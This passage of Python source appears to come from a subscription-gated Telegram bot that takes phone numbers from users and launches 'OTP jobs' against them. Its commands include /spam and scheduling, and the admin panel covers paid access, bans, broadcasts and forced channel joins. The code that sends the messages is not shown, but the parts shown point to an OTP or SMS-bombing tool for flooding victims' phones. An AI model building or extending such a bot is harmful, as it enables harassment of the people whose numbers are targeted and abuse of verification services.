        _mutate(_m)
        await _safe_edit(q, "🧹 Cleared channel + group.", reply_markup=kb_force())
        return

    if data == "admin:setchannel":
        pending_input[uid] = "setchannel"
        await _safe_edit(
            q,
            "📢 Send the channel username, link, or numeric ID.\n"
            "Example: @mychannel  |  https://t.me/mychannel  |  -1001234567890",
            reply_markup=kb_cancel("admin:force"),
        )
        return

    if data == "admin:setgroup":
        pending_input[uid] = "setgroup"
        await _safe_edit(
            q,
            "👥 Send the group username, link, or numeric ID.\n"
            "Example: @mygroup  |  https://t.me/mygroup  |  -1009876543210",
            reply_markup=kb_cancel("admin:force"),
        )
        return

    if data == "admin:adduser":
        pending_input[uid] = "adduser"
        await _safe_edit(
            q,
            "➕ Send: <code>user_id days</code>\n"
            "Example: <code>8109124417 30</code>\n"
            "Or for forever: <code>8109124417 forever</code>",
            parse_mode="HTML",
            reply_markup=kb_cancel("admin:users"),
        )
        return

    if data == "admin:removeuser":
        pending_input[uid] = "removeuser"
        await _safe_edit(
            q,
            "➖ Send the user ID to remove access:",
            reply_markup=kb_cancel("admin:users"),
        )
        return

    if data == "admin:ban":
        pending_input[uid] = "ban"
        await _safe_edit(
            q,
            "🚫 Send the user ID to ban:",
            reply_markup=kb_cancel("admin:bans"),
        )
        return

    if data == "admin:unban":
        pending_input[uid] = "unban"
        await _safe_edit(
            q,
            "✅ Send the user ID to unban:",
            reply_markup=kb_cancel("admin:bans"),
        )
        return

    if data == "admin:list_access":
        access = _access_cache
        now = time.time()
        if not access:
            text = "📋 No users have access."
        else:
            lines = []
            for k, v in access.items():
                if v == -1:
                    lines.append(f"• {k} — ♾ forever")
                else:
                    left = max(0.0, (float(v) - now) / 86400)
                    if left > 0:
                        lines.append(f"• {k} — {left:.1f}d")
            text = "📋 Accessed Users:\n" + ("\n".join(lines) if lines else "(none active)")
        await _safe_edit(q, text[:4000], reply_markup=kb_users())
        return

    if data == "admin:list_bans":
        bans = sorted(_bans_cache)
        text = "🚫 Banned Users:\n" + ("\n".join(f"• {b}" for b in bans) if bans else "(none)")
        await _safe_edit(q, text[:4000], reply_markup=kb_bans())
        return

    if data == "admin:stats":
        now = time.time()
        active = sum(1 for v in _access_cache.values() if v == -1 or (v != -1 and float(v) > now))
        forever = sum(1 for v in _access_cache.values() if v == -1)
        known = len(_known_cache)
        banned = len(_bans_cache)
        running = sum(len(v) for v in active_jobs.values())
        enabled, ch, grp = force_join_config()
        text = (
            f"📊 Bot Stats\n\n"
            f"👑 Owners: {len(OWNER_IDS)}\n"
            f"👥 Known users: {known}\n"
            f"✅ Active access: {active} (♾ {forever} forever)\n"
            f"🚫 Banned: {banned}\n"
            f"⚙️ Running OTP jobs: {running}\n\n"
            f"🌐 Open mode: {'🟢 ON' if is_open_mode() else '🔴 OFF'}\n"
            f"📢 Force join: {'🟢 ON' if enabled else '🔴 OFF'}\n"
            f"  • Channel: {ch or '(none)'}\n"
            f"  • Group: {grp or '(none)'}"
        )
        await _safe_edit(q, text, reply_markup=kb_admin_panel())
        return

    if data == "admin:broadcast":
        pending_input[uid] = "broadcast"
        await _safe_edit(
            q,
            "📣 Send the message text to broadcast to all known users + accessed users.\n"
            "(Reply to a message with /broadcast works too.)",
            reply_markup=kb_cancel("admin:panel"),
        )
        return


# ─── TEXT HANDLER ─────────────────────────────────────────────────────────────
async def on_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    text = (update.message.text or "").strip()
    if not text:
        return

    # 1) custom reply-keyboard navigation (private only)
    if update.effective_chat.type == "private":
        reply_action = REPLY_ACTIONS.get(text)
        if reply_action:
            pending_input.pop(uid, None)
            await _handle_reply_nav(update, context, reply_action)
            return

    # 2) pending admin input (private only)
    action = pending_input.get(uid)
    if action and is_owner(uid) and update.effective_chat.type == "private":
        pending_input.pop(uid, None)
        await _handle_pending(update, context, action, text)
        return

    # 3) plain phone numbers in private chat
    if update.effective_chat.type != "private":
        return
    if not await gate(update, context):
        return
    phones = extract_phones(text)
    if not phones:
        return
    reply = await start_jobs_multi(
        uid, phones, update.effective_chat.id, context.bot
    )
    await update.message.reply_text(reply)


async def _handle_pending(update: Update, context: ContextTypes.DEFAULT_TYPE,
                          action: str, text: str):
    if action == "adduser":
        parts = text.split()
        if len(parts) < 2:
            await update.message.reply_text("Format: user_id days | user_id forever")
            return
        try:
            target = int(parts[0])
        except ValueError:
            await update.message.reply_text("user_id must be a number.")
            return
        tok = parts[1].lower()
        if tok == "forever":
            _mutate(lambda d: d["access"].__setitem__(str(target), -1))
            await update.message.reply_text(f"✅ {target} → FOREVER access.")
        else:
            try:
                days = float(tok)
            except ValueError:
                await update.message.reply_text("days must be a number or 'forever'.")
                return
            _mutate(lambda d: d["access"].__setitem__(str(target), time.time() + days * 86400))
            await update.message.reply_text(f"✅ {target} → {days} day(s).")
        return

    if action == "removeuser":
        try:
            target = int(text.strip())
        except ValueError:
            await update.message.reply_text("user_id must be a number.")
            return
        _mutate(lambda d: d["access"].pop(str(target), None))
        await update.message.reply_text(f"✅ Removed {target} (if present).")
        return

    if action == "ban":
        try:
            target = int(text.strip())
        except ValueError:
            await update.message.reply_text("user_id must be a number.")
            return
        def _m(d):
            bans = set(int(x) for x in d.get("bans", []))
            bans.add(target)
            d["bans"] = list(bans)
        _mutate(_m)
        await stop_jobs(target, phone=None)
        await update.message.reply_text(f"🚫 Banned {target} + stopped their jobs.")
        return

    if action == "unban":
        try:
            target = int(text.strip())
        except ValueError:
            await update.message.reply_text("user_id must be a number.")
            return
        def _m(d):
            d["bans"] = [int(x) for x in d.get("bans", []) if int(x) != target]
        _mutate(_m)
        await update.message.reply_text(f"✅ Unbanned {target} (if was banned).")
        return

    if action == "setchannel":
        _mutate(lambda d: d.__setitem__("force_channel", text.strip()))
        await update.message.reply_text(f"📢 Channel set to: {text.strip()}")
        return

    if action == "setgroup":
        _mutate(lambda d: d.__setitem__("force_group", text.strip()))
        await update.message.reply_text(f"👥 Group set to: {text.strip()}")
        return

    if action == "broadcast":
        users = set(_known_cache)
        for k in _access_cache:
            if str(k).lstrip("-").isdigit():
                users.add(int(k))
        users.update(OWNER_IDS)
        sent = failed = 0
        for u in users:
            try:
                await context.bot.send_message(u, text)
                sent += 1
                await asyncio.sleep(0.05)
            except Exception:
                failed += 1
        await update.message.reply_text(f"📣 Broadcast done. Sent: {sent} | Failed: {failed}")
        return


# ─── ERROR HANDLER ────────────────────────────────────────────────────────────
async def on_error(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    err = context.error
    if isinstance(err, Conflict):
        log.warning("Conflict: %s", err)
        return
    if isinstance(err, NetworkError) or isinstance(err, httpx.ConnectError):
        log.warning("Network transient: %s", err)
        return
    if isinstance(err, (BadRequest, Forbidden)):
        log.warning("Telegram API reject: %s", err)
        return

    log_exception("Unhandled bot error", err if isinstance(err, BaseException) else Exception(str(err)))
    try:
        await alert_owners(
            context.bot,
            f"🔥 Unhandled error\n{type(err).__name__}: {err}",
            key=f"err:{type(err).__name__}",
        )
    except Exception:
        pass


# ─── SHUTDOWN ─────────────────────────────────────────────────────────────────
async def _shutdown(application: Application):
    total = sum(len(v) for v in active_jobs.values())
    log.info("shutdown: cancelling %d active job(s)", total)
    for jobs in list(active_jobs.values()):
        for t in list(jobs.values()):
            t.cancel()
    await asyncio.sleep(0.4)
    log.info("shutdown complete")


# ─── MAIN ─────────────────────────────────────────────────────────────────────
def main():
    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_shutdown(_shutdown)
        .build()
    )

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("menu", cmd_start))
    app.add_handler(CommandHandler("help", cmd_start))
    app.add_handler(CommandHandler("spam", cmd_spam))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("schedule", cmd_schedule))
    app.add_handler(CommandHandler("off", cmd_off))
    app.add_handler(CommandHandler(["unschedule", "unshedule"], cmd_unschedule))

    app.add_handler(CommandHandler("admin", cmd_admin))
    app.add_handler(CommandHandler("panel", cmd_admin))
    app.add_handler(CommandHandler("adduser", cmd_adduser))
    app.add_handler(CommandHandler("removeuser", cmd_removeuser))
    app.add_handler(CommandHandler("ban", cmd_ban))
    app.add_handler(CommandHandler("unban", cmd_unban))
    app.add_handler(CommandHandler("open", cmd_open))
    app.add_handler(CommandHandler("lock", cmd_lock))
    app.add_handler(CommandHandler("broadcast", cmd_broadcast))

    app.add_handler(CallbackQueryHandler(cb_router))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))

    app.add_error_handler(on_error)

    log.info("Bot starting… owners=%s", OWNER_IDS)
    app.run_polling(
        allowed_updates=Update.ALL_TYPES,
        drop_pending_updates=True,
    )


if __name__ == "__main__":
    main()